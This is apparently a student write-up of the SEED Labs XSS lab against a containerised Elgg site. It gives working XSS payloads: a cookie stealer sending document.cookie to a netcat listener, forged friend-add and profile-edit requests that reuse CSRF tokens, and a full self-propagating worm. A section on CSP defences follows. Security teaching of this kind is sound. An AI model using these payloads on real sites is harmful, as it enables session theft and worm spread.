# Cross-Site Scripting (XSS) Attack Lab

This lab teaches you how to exploit XSS vulnerabilities and defend against them using Content Security Policy (CSP).

## Objectives
- Launch XSS attacks to display alerts and steal cookies
- Forge HTTP requests to add friends and modify profiles
- Create self-propagating XSS worms
- Implement CSP defenses against XSS attacks

---

## Setup

**NOTE:** Have a complete Lab Setup, Visit https://seedsecuritylabs.org/

### 1. Download and Extract Lab Files
- (Optional) Download `Labsetup.zip` from https://seedsecuritylabs.org/
- Extract and navigate to folder:
```bash
unzip Labsetup.zip
cd Labsetup
```

### 2. Configure Hosts
```bash
sudo nano /etc/hosts

# Add these lines:
10.9.0.5 www.seed-server.com
10.9.0.5 www.example32a.com
10.9.0.5 www.example32b.com
10.9.0.5 www.example32c.com
10.9.0.5 www.example60.com
10.9.0.5 www.example70.com
```

### 3. Start Containers
```bash
docker-compose up -d

# or

dcup
```

### 4. Check Containers Running
```bash
docker ps
```

You should see 2 containers: elgg web server, mysql database

### 5. Open Website
Open browser: `http://www.seed-server.com`

**User Accounts:**
```
Username: admin     Password: seedelgg
Username: alice     Password: seedalice
Username: samy      Password: seedsamy
Username: boby      Password: seedboby
Username: charlie   Password: seedcharlie
```

### 6. Install Firefox Add-on

Install "HTTP Header Live" add-on in Firefox for capturing HTTP requests.

---

## Task 1: Display Alert Window

**Goal:** Embed JavaScript to show alert when someone views your profile

### Steps:

1. Login as Samy:
   - Go to `http://www.seed-server.com`
   - Username: `samy`
   - Password: `seedsamy`

2. Edit Profile:
   - Click username "Samy" (top right)
   - Click "Edit Profile"
   - Find "Brief description" field

3. Inject Code:
   ```html
   <script>alert('XSS');</script>
   ```

4. Click "Save"

![Samy Inject](images/samyalert.png)

5. Test Attack:
   - Logout
   - Login as Alice (username: `alice`, password: `seedalice`)
   - Click "Members" → Click "Samy"
   - Alert box appears!

![Alice Popup](images/alicealert.png)

**Explanation:** The browser executes the JavaScript code embedded in Samy's profile. The `<script>` tag makes the browser run the code, and `alert()` creates a popup.

---

## Task 2: Display Cookies

**Goal:** Display victim's cookies in alert box

### Steps:

1. Login as Samy

2. Edit Profile → "Brief description"

3. Replace code with:
   ```html
   <script>alert(document.cookie);</script>
   ```
![Samy Cookie Inject](images/samycookies.png)

4. Save

5. Test:
   - Logout
   - Login as Alice
   - Visit Samy's profile
   - Alert shows Alice's cookies!

![Alice Cookies Alert](images/alicecookies.png)

**Explanation:** `document.cookie` contains all cookies for the current domain, including session tokens. An attacker could use this to hijack the user's session.

---

## Task 3: Steal Cookies

**Goal:** Send victim's cookies to attacker's machine

### Steps:

#### 1. Start Attacker's Listener

Open terminal on your VM:
```bash
nc -lknv 5555
```

Leave this running!

#### 2. Inject Cookie-Stealing Code

1. Login as Samy

2. Edit Profile → Go to "About Me" field

3. **Click "Edit HTML"** (top right of About Me box)

4. Enter code:
   ```html
   <script>
   document.write('<img src=http://10.9.0.1:5555?c=' + escape(document.cookie) + ' >');
   </script>
   ```

5. Save

![Inject Stealer](images/samylistener.png)

#### 3. Test Attack

1. Logout
2. Login as Alice
3. Visit Samy's profile
4. Check netcat terminal → You see the cookies!

![Stolen Cookies](images/alicelistener.png)

**Explanation:** The code creates an invisible `<img>` tag. The browser automatically makes an HTTP GET request to load the image, which includes cookies as URL parameter. The netcat listener captures this request.

---

## Task 4: Add Friend Attack

**Goal:** Automatically add Samy as friend when someone views his profile

### Steps:

#### 1. Analyze Add Friend Request

1. Login as Alice

2. Open HTTP Header Live

3. Visit Charlie's profile

4. Click "Add Friend"

5. In HTTP Header Live, find GET request,

![HTTP GET Request](images/charlieget.png)

Note: `friend=58` here 58 is Charlie's GUID

#### 2. Find Samy's GUID

Login as Samy, open browser console (F12) and search `guid` in filter or type,

```javascript
elgg.session.user.guid
```

Samy's GUID is **59**

![Samy GUID](images/samyguid.png)

#### 3. Create Attack Code

1. Login as Samy

2. Edit Profile → "About Me" field

3. **Click "Edit HTML"**

4. Enter code (replace 59 with actual GUID if different):
   ```html
   <script type="text/javascript">
   window.onload = function () {
     var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
     var token="&__elgg_token="+elgg.security.token.__elgg_token;
     
     var sendurl="http://www.seed-server.com/action/friends/add?friend=59" + ts + token;
     
     var Ajax=new XMLHttpRequest();
     Ajax.open("GET", sendurl, true);
     Ajax.send();
   }
   </script>
   ```

5. Save

#### 4. Test Attack

1. Logout
2. Login as Alice
3. Visit Samy's profile
4. Check Alice's friends → Samy is added!

![Alices Friends](images/alicefriend.png)

### Questions:

**Q1: Why do we need `ts` and `token` lines?**

Answer: Elgg uses CSRF protection with timestamp (`__elgg_ts`) and security token (`__elgg_token`). These must be included in every state-changing request. The code extracts them from `elgg.security.token` object, which contains the victim's valid tokens.

**Q2: If Elgg only has Editor mode (no Text mode), can you still attack?**

Answer: Yes, but harder. You could: (1) Use external JavaScript with `<script src="http://attacker.com/attack.js">`, or (2) Adapt code to work with extra HTML tags the editor adds. The attack is still possible but requires more testing.

---

## Task 5: Modify Profile Attack

**Goal:** Change victim's "About Me" to say "Samy is my hero"

### Steps:

#### 1. Analyze Profile Edit Request

1. Login as Alice

2. Open HTTP Header Live

3. Edit Alice's profile (change "About Me")

4. Click Save

5. Find POST request to `/action/profile/edit`

6. Note parameters:
   - `name=Alice`
   - `description=...`
   - `accesslevel[description]=2`
   - `guid=56` (Alice's GUID)
   - `__elgg_ts=...`
   - `__elgg_token=...`

![POST Parameters](images/alicepost.png)

#### 2. Confirm Samy's GUID

Samy's GUID is **59** (verify in browser console)

#### 3. Create Attack Code

1. Login as Samy

2. Edit Profile → "About Me"

3. **Click "Edit HTML"**

4. Enter code:
   ```html
   <script type="text/javascript">
   window.onload = function(){
     var userName="&name="+elgg.session.user.name;
     var guid="&guid="+elgg.session.user.guid;
     var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
     var token="&__elgg_token="+elgg.security.token.__elgg_token;
     
     var content="description=Samy is my hero!" + userName + "&accesslevel[description]=2" + guid + ts + token;
     
     var samyGuid=59;
     var sendurl="http://www.seed-server.com/action/profile/edit";
     
     if(elgg.session.user.guid!=samyGuid)
     {
       var Ajax=null;
       Ajax=new XMLHttpRequest();
       Ajax.open("POST", sendurl, true);
       Ajax.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
       Ajax.send(content);
     }
   }
   </script>
   ```

5. Save

#### 4. Test Attack

1. Logout
2. Login as Alice
3. Visit Samy's profile
4. Check Alice's profile → "About Me" says "Samy is my hero!"

![Modified Profile](images/aliceabout.png)

### Question:

**Q3: Why do we need the `if` statement? What happens without it?**

Answer: The `if(elgg.session.user.guid!=samyGuid)` prevents Samy from modifying his own profile. Without it, when Samy views his profile, the code executes and overwrites his "About Me" with "Samy is my hero!", erasing the attack code itself. The attack breaks because the malicious JavaScript is gone.

---

## Task 6: Self-Propagating Worm

**Goal:** Create a worm that copies itself to victim profiles (like the real Samy Worm)

### Background:

In 2005, Samy Kamkar created an XSS worm on MySpace that:
- Added Samy as a friend
- Changed profiles to say "samy is my hero"
- Copied itself to victim profiles
- Infected over 1 million users in 20 hours

### Steps:

#### 1. Create Complete Worm

1. Login as Samy

2. Edit Profile → "About Me"

3. **Click "Edit HTML"**

4. Enter this complete worm (replace 59 with Samy's GUID):
   ```html
   <script id="worm" type="text/javascript">
   window.onload = function(){
     var userName="&name="+elgg.session.user.name;
     var guid="&guid="+elgg.session.user.guid;
     var ts="&__elgg_ts="+elgg.security.token.__elgg_ts;
     var token="&__elgg_token="+elgg.security.token.__elgg_token;
     
     var samyGuid=59;
     
     if(elgg.session.user.guid!=samyGuid){
       
       // PART 1: Add Samy as friend
       var friendUrl="http://www.seed-server.com/action/friends/add?friend=" + samyGuid + ts + token;
       var friendAjax=new XMLHttpRequest();
       friendAjax.open("GET", friendUrl, true);
       friendAjax.send();
       
       // PART 2: Copy worm to victim's profile
       var headerTag = "<script id=\"worm\" type=\"text/javascript\">";
       var jsCode = document.getElementById("worm").innerHTML;
       var tailTag = "</" + "script>";
       var wormCode = encodeURIComponent(headerTag + jsCode + tailTag);
       
       var content="description=" + wormCode + userName + "&accesslevel[description]=2" + guid + ts + token;
       
       var profileUrl="http://www.seed-server.com/action/profile/edit";
       var profileAjax=new XMLHttpRequest();
       profileAjax.open("POST", profileUrl, true);
       profileAjax.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
       profileAjax.send(content);
     }
   }
   </script>
   ```

5. Save

#### 2. Test Propagation

**Generation 0:** Samy (original)

1. Logout

**Generation 1:** Alice gets infected

2. Login as Alice

3. Visit Samy's profile

4. Check:
   - Alice's friends → Samy added ✓
   - Alice's "About Me" (Edit HTML) → Contains worm code ✓

![Alice Infected](images/aliceworm.png)

**Generation 2:** Charlie infected by Alice

5. Logout

6. Login as Charlie

7. Visit **Alice's profile** (not Samy's!)

8. Check:
   - Charlie's friends → Samy added ✓

![Charlie Friend](images/charliefriend.png)

   - Charlie's "About Me" → Contains worm code ✓

![Charlie Infected](images/charlieworm.png)

**Explanation:**

The worm has three phases:

1. **Friend Addition:** Sends GET request to add Samy as friend

2. **Self-Replication:** Uses `document.getElementById("worm").innerHTML` to read its own code from the page. The `id="worm"` lets it find itself. It reconstructs complete script tags and URL-encodes the code.

3. **Profile Modification:** Sends POST request to modify victim's profile with the worm code. Victim becomes an attacker for next generation.

This creates exponential spread:
- Generation 0: 1 user (Samy)
- Generation 1: 10 users view Samy → 10 infected
- Generation 2: Each viewed by 10 → 100 infected
- Generation 3: 1,000 infected
- Within hours: Millions infected

---

## Task 7: Defeating XSS with CSP

**Goal:** Understand how Content Security Policy prevents XSS

### What is CSP?

CSP restricts where JavaScript can load from by:
- Blocking inline JavaScript by default
- Using nonces (random tokens) for trusted inline scripts
- Whitelisting trusted domains

### Part 1: Initial Testing

#### 1. Visit Three Websites

Open Firefox and visit:
```
http://www.example32a.com
```
![Parameters of A](images/a.png)

```
http://www.example32b.com
```
![Parameters of b](images/b.png)

```
http://www.example32c.com
```
![Parameters of c](images/c.png)


#### 2. Observe Results

Each page has 6 areas testing different JavaScript:

| Area | Test |
|------|------|
| 1 | Inline with nonce `111-111-111` |
| 2 | Inline with nonce `222-222-222` |
| 3 | Inline with NO nonce |
| 4 | External from same domain |
| 5 | External from `example60.com` |
| 6 | External from `example70.com` |


#### 3. Test Button Click

Click button on all three sites:
- **example32a**: Alert appears ✓
- **example32b**: Nothing happens ✗
- **example32c**: Nothing happens ✗

![Clicking Button A](images/a1.png)

CSP blocks inline event handlers like `onclick`.

### Part 2: Modify example32b

**Goal:** Make Areas 5 and 6 both show "OK"

#### 1. Access Container

```bash
docker ps
docker exec -it <container_id> /bin/bash
```

#### 2. Edit Apache Config

```bash
nano /etc/apache2/sites-available/apache_csp.conf
```

#### 3. Find example32b Section

Change this:
```apache
<VirtualHost *:80>
DocumentRoot /var/www/csp
ServerName www.example32b.com
DirectoryIndex index.html
Header set Content-Security-Policy " \
default-src 'self'; \
script-src 'self' *.example70.com \
"
</VirtualHost>
```

To this:
```apache
<VirtualHost *:80>
DocumentRoot /var/www/csp
ServerName www.example32b.com
DirectoryIndex index.html
Header set Content-Security-Policy " \
default-src 'self'; \
script-src 'self' *.example60.com *.example70.com \
"
</VirtualHost>
```

**Change:** Added `*.example60.com`

#### 4. Restart Apache

```bash
service apache2 restart
exit
```

#### 5. Test

Reload `http://www.example32b.com` (Ctrl+Shift+R):
- Area 5: **OK** ✓
- Area 6: **OK** ✓

![Example32b Fixed](images/b1.png)

### Part 3: Modify example32c

**Goal:** Make Areas 1, 2, 4, 5, and 6 all show "OK"

#### 1. Access Container

```bash
docker exec -it <container_id> /bin/bash
```

#### 2. Edit PHP File

```bash
nano /var/www/csp/phpindex.php
```

#### 3. Modify CSP Header

Change this:
```php
<?php
$cspheader = "Content-Security-Policy:".
"default-src 'self';".
"script-src 'self' 'nonce-111-111-111' *.example70.com".
"";
header($cspheader);
?>
<?php include 'index.html';?>
```

To this:
```php
<?php
$cspheader = "Content-Security-Policy:".
"default-src 'self';".
"script-src 'self' 'nonce-111-111-111' 'nonce-222-222-222' *.example60.com *.example70.com".
"";
header($cspheader);
?>
<?php include 'index.html';?>
```

**Change:** Added `'nonce-222-222-222'` and `*.example60.com`


#### 4. Save and Exit

```bash
# Save: Ctrl+O, Enter, Ctrl+X
exit
```

#### 5. Test

Reload `http://www.example32c.com` (Ctrl+Shift+R):
- Areas 1,2,4,5,6: **OK** ✓
- Area 3: **Failed** ✓ (correct - no nonce)

![Example32c Fixed](images/c1.png)

### Questions:

**Q1: How does CSP prevent XSS attacks?**

Answer: CSP prevents XSS by:

1. **Blocking inline scripts:** All our attacks (Task 1-6) used inline `<script>` tags. CSP blocks these by default.

2. **Whitelisting sources:** Only JavaScript from trusted domains executes. Even if attacker injects `<script src="evil.com/malware.js">`, it won't run because `evil.com` isn't whitelisted.

3. **Using nonces:** For necessary inline scripts, CSP requires random nonces. Attackers can't guess these, so their injected code won't have valid nonces.

4. **Blocking event handlers:** Prevents XSS through attributes like `onclick`, `onerror`, `onload`.

If Elgg had CSP enabled, all 6 XSS attacks would fail because the injected code has no valid nonce and isn't from a whitelisted source.

**Q2: CSP Policy Directives?**

Answer:
```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-XXX' *.trusted.com
```

- `default-src 'self'`: Default for all resources - only from same origin
- `script-src 'self'`: Allow scripts from same domain
- `'nonce-XXX'`: Allow inline scripts with this specific nonce
- `*.trusted.com`: Allow scripts from this domain

**Q3: Why is CSP effective?**

Answer: CSP addresses the root cause of XSS - browsers can't distinguish trusted code from attacker code in traditional HTML. CSP separates them by:
- Blocking all inline code (attacker's main vector)
- Only allowing code from whitelisted sources
- Requiring cryptographic nonces for necessary inline code

This makes XSS attacks extremely difficult even if input validation fails.

---

## Credits

SEED Labs by Wenliang Du - https://seedsecuritylabs.org/